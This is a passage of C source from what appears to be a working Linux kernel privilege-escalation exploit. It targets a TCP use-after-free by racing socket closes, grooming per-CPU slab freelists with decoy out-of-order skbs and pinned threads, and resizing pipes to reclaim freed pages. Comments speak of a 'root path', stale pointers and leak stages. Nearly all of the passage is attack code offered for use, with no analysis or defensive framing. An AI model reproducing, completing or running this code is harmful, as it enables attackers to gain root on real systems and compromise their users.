	if (d == NULL || d->pairs == NULL || d->llens == NULL ||
	    d->wnds == NULL || d->count == 0 || d->ncpu <= 0)
		return 0;
	for (i = 0; i < d->count; i++)
		if (d->llens[i] > max_l)
			max_l = d->llens[i];
	if (max_l < 2U)
		return 0;
	fill = malloc(max_l);
	lost = malloc(max_l);
	done = calloc(d->count, 1);
	if (fill == NULL || lost == NULL || done == NULL) {
		free(fill);
		free(lost);
		free(done);
		if (d->failed != NULL)
			for (i = 0; i < d->count; i++)
				d->failed[i] = 1;
		return 0;
	}
	memset(fill, 'D', max_l);
	memset(lost, 'L', max_l);
	for (k = 0; k < (unsigned int)d->ncpu; k++)
		if (d->cpus[k] != exclude_cpu)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	if (nallowed == 0)
		for (k = 0; k < (unsigned int)d->ncpu; k++)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	orig_cpu = sched_getcpu();
	for (k = 0; k < nallowed; k++) {
		if (pin_current_thread((int)allowed[k]) == 0) {
			arm_cpu = (int)allowed[k];
			break;
		}
	}
	if (arm_cpu < 0) {
		if (d->failed != NULL)
			for (i = 0; i < d->count; i++)
				d->failed[i] = 1;
		free(fill);
		free(lost);
		free(done);
		return 0;
	}
	remaining = d->count;
	for (i = 0; i < d->count; i++)
		if (d->failed != NULL && d->failed[i]) {
			done[i] = 1;
			remaining--;
		}
	deadline = deadline_after_ms(3000U);
	while (remaining != 0U && !stopping() &&
	       monotonic_ns() < deadline) {
		unsigned int progress = 0;

		for (i = 0; i < d->count; i++) {
			struct tcp_info info;
			socklen_t size = sizeof(info);
			unsigned int chunk;

			if (done[i])
				continue;
			memset(&info, 0, sizeof(info));
			if (getsockopt(d->pairs[i].tx, IPPROTO_TCP, TCP_INFO,
				       &info, &size) != 0) {
				bad_state++;
				if (d->failed != NULL)
					d->failed[i] = 1;
				done[i] = 1;
				remaining--;
				continue;
			}
			if (info.tcpi_snd_wnd == 0U) {
				if (info.tcpi_unacked != 0U) {
					progress = 1;
					continue;
				}
				if (info.tcpi_notsent_bytes != 0U) {
					/* Unsent D ahead of L at a closed
					 * window cannot be repaired without
					 * draining the receiver. */
					timeout_count++;
					if (d->failed != NULL)
						d->failed[i] = 1;
					done[i] = 1;
					remaining--;
					continue;
				}
				if (set_integer_option(d->pairs[i].tx,
						       IPPROTO_TCP,
						       TCP_CORK, 1) != 0 ||
				    send_once_eor(d->pairs[i].tx, lost,
						  (size_t)d->llens[i] - 1U) != 0) {
					bad_state++;
					if (d->failed != NULL)
						d->failed[i] = 1;
					done[i] = 1;
					remaining--;
					continue;
				}
				memset(&info, 0, sizeof(info));
				if (getsockopt(d->pairs[i].tx, IPPROTO_TCP,
					       TCP_INFO, &info, &size) != 0 ||
				    info.tcpi_snd_wnd != 0U ||
				    info.tcpi_unacked != 0U ||
				    info.tcpi_notsent_bytes !=
					    (int32_t)(d->llens[i] - 1U)) {
					bad_state++;
					if (d->failed != NULL)
						d->failed[i] = 1;
				} else {
					armed++;
				}
				done[i] = 1;
				remaining--;
				progress = 1;
				continue;
			}
			if (info.tcpi_unacked != 0U ||
			    info.tcpi_notsent_bytes != 0U) {
				progress = 1;
				continue;
			}
			chunk = info.tcpi_snd_wnd < d->llens[i] ?
				info.tcpi_snd_wnd : d->llens[i];
			if (chunk == 0U ||
			    send_once(d->pairs[i].tx, fill,
				      (size_t)chunk) != 0) {
				bad_state++;
				if (d->failed != NULL)
					d->failed[i] = 1;
				done[i] = 1;
				remaining--;
				continue;
			}
			progress = 1;
		}
		if (remaining == 0U)
			break;
		if (!progress) {
			if (monotonic_ns() >= deadline || stopping())
				break;
			usleep(1000);
		}
	}
	for (i = 0; i < d->count; i++) {
		if (done[i])
			continue;
		timeout_count++;
		if (d->failed != NULL)
			d->failed[i] = 1;
	}
	free(fill);
	free(lost);
	free(done);
	if (timeout_count != 0U || bad_state != 0U)
		fprintf(stderr,
			"DECOY_ARM_WAIT_FAIL timeout=%u bad_state=%u armed=%u/%u\n",
			timeout_count, bad_state, armed, d->count);
	if (orig_cpu >= 0)
		(void)pin_current_thread(orig_cpu);
	d->sent = armed;
	return armed;
}

/* Combined arm helper: fill the receive window with D and queue the
 * corked sub-MSS L gap.  Called before close(old_fd)/close(q_fd) and
 * before the guard drain so every D/L allocation happens while the stale
 * slot is still live. */
static unsigned int decoy_arm_l(struct decoy_set *d, int exclude_cpu)
{
	unsigned int sent = decoy_arm_l_send(d, exclude_cpu);
	unsigned int armed = decoy_arm_l_wait(d, exclude_cpu);

	return sent < armed ? sent : armed;
}

static void decoy_alloc_b_slice(struct decoy_set *d,
				const unsigned char *behind,
				unsigned int first, unsigned int end, int cpu)
{
	unsigned int i;

	if (first >= end)
		return;
	if (sched_getcpu() != cpu && pin_current_thread(cpu) != 0) {
		if (d->failed != NULL)
			for (i = first; i < end; i++)
				d->failed[i] = 1;
		return;
	}
	for (i = first; i < end; i++) {
		struct tcp_info info;
		socklen_t size = sizeof(info);
		int32_t want;

		if (d->failed != NULL && d->failed[i])
			continue;
		if (set_integer_option(d->pairs[i].tx, IPPROTO_TCP,
				       TCP_CORK, 1) != 0 ||
		    send_once(d->pairs[i].tx, behind,
			      (size_t)FULL_LEAK_AUX_B_SIZE) != 0) {
			if (d->failed != NULL)
				d->failed[i] = 1;
			continue;
		}
		want = (int32_t)(d->llens[i] - 1U) +
		       (int32_t)FULL_LEAK_AUX_B_SIZE;
		memset(&info, 0, sizeof(info));
		if (getsockopt(d->pairs[i].tx, IPPROTO_TCP, TCP_INFO,
			       &info, &size) != 0 ||
		    info.tcpi_snd_wnd != 0U ||
		    info.tcpi_unacked != 0U ||
		    info.tcpi_notsent_bytes != want) {
			if (d->failed != NULL)
				d->failed[i] = 1;
			continue;
		}
	}
}

/* Allocate the corked B skbs for pairs [first, end) on @cpu without
 * sending them yet.  Used by the Stage B/C root path to sweep old_cpu's
 * per-CPU fclone partial list immediately after the victim root is
 * detected (before the slower q_cpu guard/spray phase), so a stale slot
 * parked on old_cpu's cpu_partial list by the cross-CPU child-purge free
 * is filled with a valid OOO decoy skb instead of a SLUB freelist
 * pointer. */
static void decoy_alloc_b_range(struct decoy_set *d, unsigned int first,
				unsigned int end, int cpu)
{
	unsigned char behind[FULL_LEAK_AUX_B_SIZE];

	if (d == NULL || d->pairs == NULL || d->count == 0 ||
	    first >= end || first >= d->count)
		return;
	if (end > d->count)
		end = d->count;
	memset(behind, 'B', sizeof(behind));
	decoy_alloc_b_slice(d, behind, first, end, cpu);
}

/* @already_allocated leading pairs have had their corked B skb allocated
 * by an earlier decoy_alloc_b_range() call (on old_cpu).  Allocate the
 * remaining B skbs here, keeping most of them on focus_cpu for the
 * primary reclaim path and spreading a small safety slice over the other
 * CPUs, then run the common phase 2 uncork/deliver sequence for every
 * pair. */
static unsigned int decoy_fire_b_split(struct decoy_set *d, int focus_cpu,
				       unsigned int already_allocated)
{
	unsigned char behind[FULL_LEAK_AUX_B_SIZE];
	unsigned char drain_buf[8192];
	unsigned int k, i, j;
	unsigned int allowed[DECOY_MAX_CPUS];
	unsigned int nallowed = 0;
	bool focus_valid = false;
	int orig_cpu;
	int b_cpu;

	if (d == NULL || d->pairs == NULL || d->wnds == NULL ||
	    d->count == 0 || d->ncpu <= 0 ||
	    already_allocated > d->count) {
		if (d != NULL) {
			d->sent = 0;
			d->ooo = 0;
			d->err_pairs = d->count;
			d->incomplete = true;
			d->incomplete_count = d->count ? d->count : 1U;
		}
		return 0;
	}
	memset(behind, 'B', sizeof(behind));
	d->sent = 0;
	d->ooo = 0;
	d->err_pairs = 0;
	d->incomplete = false;
	d->incomplete_count = 0;
	orig_cpu = sched_getcpu();
	if (focus_cpu >= 0) {
		for (k = 0; k < (unsigned int)d->ncpu; k++) {
			if (d->cpus[k] == focus_cpu) {
				focus_valid = true;
				break;
			}
		}
	}
	for (k = 0; k < (unsigned int)d->ncpu; k++)
		if (!focus_valid || d->cpus[k] != focus_cpu)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	if (nallowed == 0)
		for (k = 0; k < (unsigned int)d->ncpu; k++)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	b_cpu = focus_valid ? focus_cpu :
		(orig_cpu >= 0 ? orig_cpu : d->cpus[0]);

	/* Phase 1: allocate every B skb while each receiver window is still
	 * held at zero by the D filler and L is corked.  L was queued with
	 * MSG_EOR, so B cannot coalesce into L's skb and must come from a
	 * fresh fclones object.  Doing ALL B allocations before draining any
	 * D skb keeps the D objects live in the fclone cache, forcing fresh
	 * slab allocations.  When focus_cpu is valid, all B allocations stay
	 * on that CPU (the stale object's CPU) to sweep as many partial-slab
	 * free slots as possible; without a valid focus CPU the allocations
	 * are spread evenly over the allowed CPUs. */
	{
		unsigned int start = already_allocated;
		unsigned int rem = d->count - start;
		unsigned int focus_n = rem;
		unsigned int spread = 0U;

		if (start != 0U && focus_valid) {
			/* Keep q_cpu coverage dominant while still giving
			 * every other allowed CPU a slice large enough to
			 * exhaust its active slab plus its at-most-4
			 * cpu_partial slabs (<=160 free objects). */
			spread = rem / 6U;
			focus_n = rem - spread;
		}
		if (focus_n != 0U)
			decoy_alloc_b_slice(d, behind, start, start + focus_n,
					    b_cpu);
		start += focus_n;
		rem -= focus_n;
		for (k = 0; k < nallowed && rem != 0; k++) {
			unsigned int share = (rem + nallowed - k - 1U) /
					     (nallowed - k);
			unsigned int slice_start = start;

			decoy_alloc_b_slice(d, behind, slice_start,
					    slice_start + share,
					    (int)allowed[k]);
			start += share;
			rem -= share;
		}
	}

	/* Phase 2: reopen the window chunk by chunk on non-focus CPUs, then
	 * uncork L and let TCP emit L followed by the already-allocated B
	 * back-to-back on the focus CPU. */
	for (i = 0; i < d->count; i += DECOY_CHUNK_PAIRS) {
		unsigned int end = i + DECOY_CHUNK_PAIRS;
		unsigned int chunk;

		if (end > d->count)
			end = d->count;
		chunk = end - i;
		if (pin_current_thread((int)allowed[(i / DECOY_CHUNK_PAIRS) %
						    nallowed]) != 0) {
			for (j = 0; j < chunk; j++)
				if (d->failed != NULL)
					d->failed[i + j] = 1;
			continue;
		}
		for (j = 0; j < chunk; j++) {
			unsigned int idx = i + j;
			unsigned int needed = d->llens[idx] + OOO_LEN;
			uint64_t deadline;

			if (d->failed != NULL && d->failed[idx])
				continue;
			for (;;) {
				ssize_t r = recv(d->pairs[idx].rx, drain_buf,
						 sizeof(drain_buf),
						 MSG_DONTWAIT);
				if (r > 0)
					continue;
				if (r < 0 && errno == EINTR)
					continue;
				break;
			}
			deadline = deadline_after_ms(200U);
			for (;;) {
				struct tcp_info info;
				socklen_t size = sizeof(info);

				memset(&info, 0, sizeof(info));
				/* L is no longer the last skb once B is
				 * queued, so the window-update ACK path
				 * emits L (one unacked segment, dropped by
				 * the rx filter); B remains the corked tail
				 * with notsent_bytes == sizeof(behind). */
				if (getsockopt(d->pairs[idx].tx, IPPROTO_TCP,
					       TCP_INFO, &info, &size) == 0 &&
				    info.tcpi_snd_wnd >= needed &&
				    info.tcpi_unacked == 1U &&
				    info.tcpi_notsent_bytes ==
					    (int32_t)sizeof(behind))
					break;
				if (monotonic_ns() >= deadline) {
					if (d->failed != NULL)
						d->failed[idx] = 1;
					break;
				}
				sched_yield();
			}
		}
		if (pin_current_thread(b_cpu) != 0) {
			for (j = 0; j < chunk; j++)
				if (d->failed != NULL)
					d->failed[i + j] = 1;
			continue;
		}
		for (j = 0; j < chunk; j++) {
			unsigned int idx = i + j;

			if (d->failed != NULL && d->failed[idx])
				continue;
			/* Clearing CORK pushes L then B back-to-back; B's
			 * skb was already allocated on this CPU in phase 1. */
			if (set_integer_option(d->pairs[idx].tx, IPPROTO_TCP,
					       TCP_CORK, 0) != 0) {
				if (d->failed != NULL)
					d->failed[idx] = 1;
				continue;
			}
			d->sent++;
		}
	}
	if (orig_cpu >= 0)
		(void)pin_current_thread(orig_cpu);
	return decoy_wait_ooo(d);
}

static unsigned int decoy_fire_b(struct decoy_set *d, int focus_cpu)
{
	return decoy_fire_b_split(d, focus_cpu, 0U);
}

/* Park every decoy descriptor in the keeper processes.  After a victim
 * purge one decoy rx socket may have had its OOO node freed through the
 * stale pointer, so none of them may ever be closed locally. */
#define DECOY_PARKED_MAX_PAIRS_DEFAULT 65536UL
#define DECOY_PARKED_MAX_PAIRS_CEILING 262144UL
static unsigned long g_decoy_parked_pairs;

static unsigned long decoy_parked_max_pairs(void)
{
	const char *e = getenv("DECOY_PARKED_MAX_PAIRS");
	unsigned long v;

	if (e == NULL || e[0] == '\0')
		return DECOY_PARKED_MAX_PAIRS_DEFAULT;
	v = strtoul(e, NULL, 0);
	if (v < 1UL || v > DECOY_PARKED_MAX_PAIRS_CEILING) {
		fprintf(stderr,
			"DECOY_PARKED_MAX_INVALID value=%s using=%lu\n",
			e, DECOY_PARKED_MAX_PAIRS_DEFAULT);
		return DECOY_PARKED_MAX_PAIRS_DEFAULT;
	}
	return v;
}

static void decoy_park(struct decoy_set *d)
{
	unsigned int i;
	int *fds;
	unsigned int n = 0;
	int held = 0;
	unsigned long parked_max;

	if (d == NULL || d->pairs == NULL)
		return;
	parked_max = decoy_parked_max_pairs();
	if (g_decoy_parked_pairs + d->count > parked_max) {
		fprintf(stderr,
			"DECOY_PARK_LIMIT parked=%lu add=%u max=%lu\n",
			g_decoy_parked_pairs, d->count, parked_max);
		distinct_quarantine("decoy park limit reached", false);
	}
	g_decoy_parked_pairs += d->count;
	fds = malloc(sizeof(int) * 2U * d->count);
	for (i = 0; i < d->count; i++) {
		if (d->pairs[i].tx >= 0 && fds != NULL)
			fds[n++] = d->pairs[i].tx;
		if (d->pairs[i].rx >= 0 && fds != NULL)
			fds[n++] = d->pairs[i].rx;
	}
	if (fds != NULL && n != 0)
		held = keeper_hold_fds(fds, n);
	free(fds);
	if (!held)
		fprintf(stderr,
			"DECOY_PARK_HELD=0 pairs=%u; keeping local descriptors open\n",
			d->count);
	for (i = 0; i < d->count; i++) {
		if (d->pairs[i].tx >= 0 && held)
			(void)close(d->pairs[i].tx);
		if (d->pairs[i].rx >= 0 && held)
			(void)close(d->pairs[i].rx);
		d->pairs[i].tx = -1;
		d->pairs[i].rx = -1;
	}
	decoy_free_arrays(d);
	d->count = 0;
}

/* Close a decoy pool whose OOO nodes are known to be live and intact:
 * the victim purge hit the fake spray skb (Stage B enforce=0, Stage C
 * helper marker, or Stage A leak success), so no decoy skb was freed via
 * the stale pointer.  Abortive close purges the normal OOO tree safely and
 * avoids TIME_WAIT port exhaustion across rounds. */
static void decoy_close_clean(struct decoy_set *d)
{
	unsigned int i;
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };

	if (d == NULL || d->pairs == NULL)
		return;
	for (i = 0; i < d->count; i++) {
		if (d->pairs[i].tx >= 0) {
			(void)setsockopt(d->pairs[i].tx, SOL_SOCKET,
					 SO_LINGER, &abortive,
					 sizeof(abortive));
			(void)close(d->pairs[i].tx);
		}
		if (d->pairs[i].rx >= 0) {
			(void)setsockopt(d->pairs[i].rx, SOL_SOCKET,
					 SO_LINGER, &abortive,
					 sizeof(abortive));
			(void)close(d->pairs[i].rx);
		}
		d->pairs[i].tx = -1;
		d->pairs[i].rx = -1;
	}
	decoy_free_arrays(d);
	d->count = 0;
}

/* Disposal after a victim purge that may have consumed one decoy B skb.
 * Intact decoy rx sockets report sk_rmem_alloc > 0 (one OOO B skb, ~1088B);
 * the pair whose B was freed through the stale pointer reports rmem==0 while
 * its OOO tree still points at the freed node.  Park only those hazardous
 * pairs in the keepers and abortively close every intact pair: this shrinks
 * the permanent keeper footprint from 8192 pairs to 0-1 pair per failed
 * purge and keeps the 65536-pair park budget for genuine hazards. */
static void decoy_dispose_after_purge(struct decoy_set *d)
{
	unsigned int i;
	int *haz;
	size_t n = 0;
	unsigned long nhaz = 0;
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	unsigned long parked_max;

	if (d == NULL || d->pairs == NULL || d->count == 0)
		return;
	haz = malloc(sizeof(int) * 2U * d->count);
	if (haz == NULL) {
		decoy_park(d);
		return;
	}
	for (i = 0; i < d->count; i++) {
		int tx = d->pairs[i].tx;
		int rx = d->pairs[i].rx;
		unsigned int rmem = 0, backlog = 0;
		bool hazard = false;

		if (tx < 0 && rx < 0)
			continue;
		if (rx >= 0) {
			if (read_socket_meminfo(rx, &rmem, &backlog) != 0 ||
			    rmem == 0U)
				hazard = true;
		} else {
			hazard = true;
		}
		if (hazard) {
			if (tx >= 0)
				haz[n++] = tx;
			if (rx >= 0)
				haz[n++] = rx;
			nhaz++;
			d->pairs[i].tx = -1;
			d->pairs[i].rx = -1;
			continue;
		}
		if (tx >= 0) {
			(void)setsockopt(tx, SOL_SOCKET, SO_LINGER, &abortive,
					 sizeof(abortive));
			(void)close(tx);
		}
		if (rx >= 0) {
			(void)setsockopt(rx, SOL_SOCKET, SO_LINGER, &abortive,
					 sizeof(abortive));
			(void)close(rx);
		}
		d->pairs[i].tx = -1;
		d->pairs[i].rx = -1;
	}
	if (nhaz != 0) {
		parked_max = decoy_parked_max_pairs();
		if (g_decoy_parked_pairs + nhaz > parked_max) {
			fprintf(stderr,
				"DECOY_PARK_LIMIT parked=%lu add=%lu max=%lu\n",
				g_decoy_parked_pairs, nhaz, parked_max);
			distinct_quarantine("decoy hazard park limit reached",
					    false);
		}
		g_decoy_parked_pairs += nhaz;
		fprintf(stderr,
			"DECOY_HAZ_PARK pairs=%lu fds=%zu intact_closed=%u\n",
			nhaz, n, d->count - (unsigned int)nhaz);
		if (n != 0 && keeper_hold_fds(haz, n)) {
			for (i = 0; i < n; i++)
				(void)close(haz[i]);
		} else if (n != 0) {
			fprintf(stderr,
				"DECOY_HAZ_PARK_HELD=0 pairs=%lu; keeping local descriptors open\n",
				nhaz);
		}
	}
	free(haz);
	decoy_free_arrays(d);
	d->count = 0;
}

/* Close a decoy pool that was prepared but never fired (race did not
 * produce a hazardous victim, or the pre-purge gate missed).  Its B
 * packets were never sent, so no OOO tree references any skb and closing
 * the normal TCP pairs is safe. */
static void decoy_discard(struct decoy_set *d)
{
	unsigned int i;

	if (d == NULL || d->pairs == NULL)
		return;
	{
		struct linger abortive = { .l_onoff = 1, .l_linger = 0 };

		for (i = 0; i < d->count; i++) {
			if (d->pairs[i].tx >= 0) {
				(void)setsockopt(d->pairs[i].tx, SOL_SOCKET,
						 SO_LINGER, &abortive,
						 sizeof(abortive));
				(void)close(d->pairs[i].tx);
			}
			if (d->pairs[i].rx >= 0) {
				(void)setsockopt(d->pairs[i].rx, SOL_SOCKET,
						 SO_LINGER, &abortive,
						 sizeof(abortive));
				(void)close(d->pairs[i].rx);
			}
			d->pairs[i].tx = -1;
			d->pairs[i].rx = -1;
		}
	}
	decoy_free_arrays(d);
	d->count = 0;
}

/* Prepare a fresh decoy pool for one slot/stage before its race (never
 * between root and close(q_fd)) and leave the caller pinned on q_cpu.
 * Every slot consumes its own pool during arm/fire, so no reusable reserve
 * is kept across slots. */
static unsigned int decoy_reuse_acquire(struct decoy_set *out,
					const struct sock_filter *filter,
					int old_cpu, int morph_cpu,
					int v_cpu, int q_cpu,
					const char *tag)
{
	int hcpu = decoy_pick_cpu(old_cpu, morph_cpu, v_cpu, q_cpu);
	int error_number;

	error_number = pin_current_thread(hcpu);
	if (error_number != 0)
		distinct_quarantine("decoy prepare CPU migration failed",
				    false);
	(void)decoy_prepare(out, filter, q_cpu);
	fprintf(stderr, "DECOY_PREPARE %s pairs=%u cpu=%d\n",
		tag, out->count, hcpu);
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("decoy prepare restore CPU failed",
				    false);
	if (out->count == 0 || out->pairs == NULL)
		return 0;
	return out->count;
}

/* A prepared pool that was never armed is discarded; there is no reuse
 * reserve (each slot prepares and consumes its own pool). */
static void decoy_reuse_return(struct decoy_set *in)
{
	if (in == NULL)
		return;
	if (in->count != 0 && in->pairs != NULL)
		decoy_discard(in);
	else
		decoy_init(in);
}

struct full_socket_pair {
	int tx;
	int rx;
};

struct full_leak_stage {
	struct pair aux;
	struct decoy_set decoys;
	struct distinct_aux_arg aux_argument;
	struct distinct_race_result race;
	pthread_t aux_thread;
	int (*pipes)[2];
	unsigned int pipes_made;
	unsigned int pipes_resized;
	unsigned int pipes_filled;
	unsigned int pipes_retired;
	bool aux_started;
	bool aux_joined;
	bool gate;
	bool candidate_valid;
};

struct full_exploit_stage {
	struct decoy_set decoys;
	struct full_socket_pair *guards;
	struct full_socket_pair *flush_guards;
	struct distinct_race_result race;
	unsigned int pairs_made;
	unsigned int flush_made;
	bool pre_armed;
	bool flush_armed;
	bool gate;
	bool post_armed;
	bool q_freed;
	bool guards_drained;
	bool sprayed;
	bool stale_purged;
};

_Static_assert(FULL_PRE_GUARD_COUNT < FULL_GUARD_COUNT,
	       "pre-guard split must leave tail guards");
_Static_assert(FULL_LEAK_MAX_STAGES + FULL_FINAL_MAX_STAGES ==
	       DISTINCT_FULL_PORT_SLOTS,
	       "leak and final stages must own disjoint port slots");
_Static_assert(FULL_GATE_ATTEMPTS_PER_STAGE <= DISTINCT_MAX_ATTEMPTS,
	       "per-stage gate attempts must fit retained-round storage");
_Static_assert(FULL_FIRST_DRAIN_COUNT < FULL_GUARD_COUNT,
	       "first drain must leave a second drain");
_Static_assert(FULL_FIRST_DRAIN_COUNT +
	       FULL_RECLAIM_CPU_COUNT * FULL_RECLAIM_GUARDS_PER_CPU ==
	       FULL_PRE_GUARD_COUNT,
	       "pre-guard tail must cover all reclaim CPUs");
_Static_assert(FULL_REMOTE_KICK_GUARDS_PER_CPU +
	       FULL_LOCAL_TAIL_GUARDS_PER_CPU ==
	       FULL_RECLAIM_GUARDS_PER_CPU,
	       "remote kick and local tail must cover each CPU reservation");
_Static_assert(FULL_LEAK_MAX_STAGES + FULL_FINAL_MAX_STAGES ==
	       DISTINCT_FULL_PORT_SLOTS,
	       "leak and final port slots must stay disjoint");

static void full_init_race_result(struct distinct_race_result *race)
{
	memset(race, 0, sizeof(*race));
	race->victim_fd = -1;
	race->q_fd = -1;
	race->old_fd = -1;
}

static void full_init_leak_stage(struct full_leak_stage *stage)
{
	memset(stage, 0, sizeof(*stage));
	decoy_init(&stage->decoys);
	stage->aux.tx = -1;
	stage->aux.rx = -1;
	full_init_race_result(&stage->race);
	atomic_init(&stage->aux_argument.ready, 0);
	atomic_init(&stage->aux_argument.l_done, 0);
	atomic_init(&stage->aux_argument.phase, 0);
	atomic_init(&stage->aux_argument.b_done, 0);
	atomic_init(&stage->aux_argument.release, 0);
	atomic_init(&stage->aux_argument.error, 0);
	atomic_init(&stage->aux_argument.q_closed, 0);
	stage->aux_argument.b_cpu = -1;
	stage->aux_argument.close_fd = -1;
	stage->aux_argument.pair = &stage->aux;
	stage->aux_argument.decoys = NULL;
}

static void full_init_exploit_stage(struct full_exploit_stage *stage)
{
	memset(stage, 0, sizeof(*stage));
	decoy_init(&stage->decoys);
	full_init_race_result(&stage->race);
}

static uint16_t full_stage_port_offset(bool final_stage, unsigned int index)
{
	unsigned int slot = final_stage ? index + FULL_LEAK_MAX_STAGES : index;

	return (uint16_t)(slot * 32U);
}

static void *full_leak_aux_thread(void *opaque)
{
	struct distinct_aux_arg *argument = opaque;
	unsigned char lost[FULL_LEAK_LOST_SIZE];
	unsigned char behind[FULL_LEAK_AUX_B_SIZE];
	unsigned char byte;
	int error_number;
	int phase;

	(void)pthread_setname_np(pthread_self(), "full-leak-aux");
	/* Keep L and B on the reclaim CPU: L arms the retransmit timer
	 * whose ACK later frees the order-3 frag page; the freed page must
	 * land on this CPU's PCP list for the pipe-ring slabs to reuse it. */
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto preparation_failure;
	pin_check_effective(argument->cpu, "aux");
	memset(lost, 'L', sizeof(lost));
	memset(behind, 'B', sizeof(behind));
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	/* Wait for phase 1: main has the root socket and is almost ready to
	 * free the stale fclone object. Send L now so that its fclone skb is
	 * allocated before the target object is released, and while the
	 * sender's initial cwnd still carries both L and the later B segment
	 * (sending L too early lets the RTO/cwnd stall B behind the dropped
	 * L segment). */
	for (;;) {
		phase = atomic_load_explicit(&argument->phase,
					     memory_order_acquire);
		if (phase != 0)
			break;
		if (stopping()) {
			error_number = ETIMEDOUT;
			goto preparation_failure;
		}
		(void)distinct_futex_wait(&argument->phase, 0);
	}
	if (phase < 0) {
		atomic_store_explicit(&argument->l_done, 1,
				      memory_order_release);
		atomic_store_explicit(&argument->b_done, 1,
				      memory_order_release);
		return NULL;
	}
	if (argument->b_cpu >= 0)
		(void)pin_current_thread(argument->b_cpu);
	error_number = send_once(argument->pair->tx, lost, sizeof(lost));
	if (error_number != 0) {
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
		atomic_store_explicit(&argument->l_done, 1,
				      memory_order_release);
		atomic_store_explicit(&argument->b_done, 1,
				      memory_order_release);
		return NULL;
	}
	atomic_store_explicit(&argument->l_done, 1, memory_order_release);
	/* Wait for phase 2: main has freed the stale fclone object. */
	for (;;) {
		phase = atomic_load_explicit(&argument->phase,
					     memory_order_acquire);
		if (phase >= 2)
			break;
		if (phase < 0) {
			atomic_store_explicit(&argument->b_done, 1,
					      memory_order_release);
			return NULL;
		}
		if (stopping()) {
			error_number = ETIMEDOUT;
			goto preparation_failure;
		}
		(void)distinct_futex_wait(&argument->phase, 1);
	}
	/* Phase 2: close q_fd (freeing the stale fclone object) and send B
	 * on the same CPU with no scheduling point in between, so B's fclone
	 * allocation pops the just-freed object from q_cpu's per-CPU
	 * freelist instead of another object from a different slab. */
	if (argument->close_fd >= 0) {
		struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
		int fd = argument->close_fd;

		argument->close_fd = -1;
		if (setsockopt(fd, SOL_SOCKET, SO_LINGER, &abortive,
			       sizeof(abortive)) != 0 ||
		    close(fd) != 0) {
			atomic_store_explicit(&argument->error, errno,
					      memory_order_release);
			atomic_store_explicit(&argument->b_done, 1,
					      memory_order_release);
			return NULL;
		}
		atomic_store_explicit(&argument->q_closed, 1,
				      memory_order_release);
	}
	error_number = send_once(argument->pair->tx, behind, sizeof(behind));
	if (error_number == 0)
		(void)recv(argument->pair->rx, &byte, sizeof(byte),
			   MSG_PEEK | MSG_DONTWAIT);
	else
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	if (error_number != 0)
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	while (atomic_load_explicit(&argument->release,
				    memory_order_acquire) == 0)
		(void)distinct_futex_wait(&argument->release, 0);
	return NULL;

preparation_failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->l_done, 1, memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	return NULL;
}

static unsigned int full_shrink_leak_pipes(int (*pipes)[2],
					   unsigned int made)
{
	unsigned int shrunk = 0;
	unsigned int i;

	for (i = 0; i < made; i++) {
		int size;

		do {
			size = fcntl(pipes[i][1], F_SETPIPE_SZ,
				     FULL_LEAK_PIPE_SHRINK_SIZE);
		} while (size < 0 && errno == EINTR);
		if (size == FULL_LEAK_PIPE_SHRINK_SIZE)
			shrunk++;
	}
	return shrunk;
}

static unsigned int full_resize_leak_pipes(int (*pipes)[2],
					   unsigned int made)
{
	unsigned int resized = 0;
	unsigned int i;
	int last_errno = 0;

	for (i = 0; i < made && !stopping(); i++) {
		int size;

		do {
			size = fcntl(pipes[i][1], F_SETPIPE_SZ,
				     FULL_LEAK_PIPE_SIZE);
		} while (size < 0 && errno == EINTR);
		if (size != FULL_LEAK_PIPE_SIZE) {
			last_errno = size < 0 ? errno : EIO;
			break;
		}
		resized++;
	}
	fprintf(stderr,
		"LEAK_PIPES resize=%u/%u size=%u errno=%d cpu=%d\n",
		resized, made, FULL_LEAK_PIPE_SIZE, last_errno,
		sched_getcpu());
	return resized;
}

static unsigned int full_close_leak_pipes(struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	unsigned int i;
	unsigned int endpoint;

	if (stage->pipes == NULL)
		return 0;
	for (i = 0; i < stage->pipes_made; i++) {
		for (endpoint = 0; endpoint < 2U; endpoint++) {
			if (stage->pipes[i][endpoint] < 0)
				continue;
			if (close(stage->pipes[i][endpoint]) != 0)
				distinct_quarantine("leak pipe close failed",
						    false);
			stage->pipes[i][endpoint] = -1;
			closed++;
		}
	}
	free(stage->pipes);
	stage->pipes = NULL;
	return closed;
}

static int full_leak_cleanup_cpu(int old_cpu, int morph_cpu, int v_cpu,
				 int q_cpu)
{
	int c;

	for (c = 0; c < 8; c++) {
		if (c == old_cpu || c == morph_cpu || c == v_cpu || c == q_cpu)
			continue;
		if (g_decoy_allowed_cpus_valid &&
		    !CPU_ISSET(c, &g_decoy_allowed_cpus))
			continue;
		return c;
	}
	return -1;
}

static void full_leak_fail_cleanup(struct full_leak_stage *stage,
				   int old_cpu, int morph_cpu,
				   int v_cpu, int q_cpu)
{
	unsigned int made = stage->pipes_made;
	unsigned int closed;
	int orig_cpu = sched_getcpu();
	int cleanup_cpu = full_leak_cleanup_cpu(old_cpu, morph_cpu, v_cpu,
						q_cpu);

	if (cleanup_cpu >= 0)
		(void)pin_current_thread(cleanup_cpu);
	closed = full_close_leak_pipes(stage);
	if (made != 0 && closed != 2U * made)
		distinct_quarantine("failed leak pipe close incomplete",
				    false);
	decoy_dispose_after_purge(&stage->decoys);
	if (cleanup_cpu >= 0 && orig_cpu >= 0)
		(void)pin_current_thread(orig_cpu);
}

